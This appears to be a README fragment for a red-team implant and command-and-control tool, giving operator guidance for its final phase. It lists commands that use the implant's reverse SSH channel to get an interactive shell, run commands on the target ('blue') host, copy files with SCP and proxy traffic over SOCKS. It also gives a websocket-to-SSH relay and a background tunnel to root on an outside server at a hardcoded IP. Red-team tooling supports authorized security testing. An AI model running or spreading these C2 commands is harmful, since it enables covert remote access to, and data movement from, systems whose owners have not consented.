## Operation

```
### PHASE IV: RTO Guidance ###
-----------------------------------------------

RTOs can connect to the new implant channel by connecting to Red rendezvous ports exposed by the implant on Red network.

Examples:
    For SSH interactive shell: ssh operator@127.0.0.1 -p 2022
    For SSH batch exec: ssh operator@127.0.0.1 -p 2022 /path/command/on/blue
    For SCP: scp -P 2022 /path/to/file/on/red  operator@127.0.0.1:/path/to/file/on/blue"

Note: To use SOCKS in browser point browser to 127.0.0.1:1080 or for system wide coverage use proxychains with the same configuration
```

## C2:

Unwrap websocket and forward to SSH port
```bash
./websockify.py --ssl-only  --cert=/Users/dimas/Code/go/src/sshpipe/websocketd/sslcert.pem --key=/Users/dimas/Code/go/src/sshpipe/websocketd/sslkey.pem 8080 167.99.88.24:22
``` 

Local SSH tunnel to proxy host in the background 
``` 
ssh  -N -f -q  -L 127.0.0.1:1080:127.0.0.1:1080 root@167.99.88.24
``` 